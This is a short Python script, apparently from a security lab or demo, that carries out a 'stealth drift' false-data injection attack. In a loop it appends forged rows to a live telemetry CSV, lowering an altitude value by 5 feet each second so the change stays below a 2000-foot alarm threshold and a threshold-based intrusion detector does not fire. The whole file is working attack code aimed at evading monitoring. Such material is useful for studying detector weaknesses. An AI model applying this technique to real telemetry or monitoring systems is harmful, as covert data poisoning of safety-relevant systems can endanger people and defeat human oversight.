import pandas as pd
import time
import os

def stealth_attack():
    primary_file = 'data/live_traffic.csv'
    drift_total = 0
    print("--- ☠️ INITIATING STEALTH DRIFT ATTACK ---")
    print("Target: Bypassing Threshold-based IDS...")

    while True:
        if os.path.exists(primary_file):
            try:
                # Read the last valid packet
                df = pd.read_csv(primary_file)
                if not df.empty:
                    latest = df.iloc[-1].copy()
                    
                    # Slowly inject drift (5ft per second)
                    # This is below the 2000ft alarm threshold
                    drift_total += 5
                    latest['Altitude_FT'] -= 5
                    latest['Bus_Status'] = "INJECTED_STEALTH"
                    
                    # Overwrite/Append the poisoned data
                    new_df = pd.DataFrame([latest])
                    new_df.to_csv(primary_file, mode='a', index=False, header=False)
                    
                    print(f">> Drift Injected: -{drift_total}ft (Monitor Status: SILENT)", end='\r')
            except: pass
        time.sleep(1)

if __name__ == "__main__":
    stealth_attack()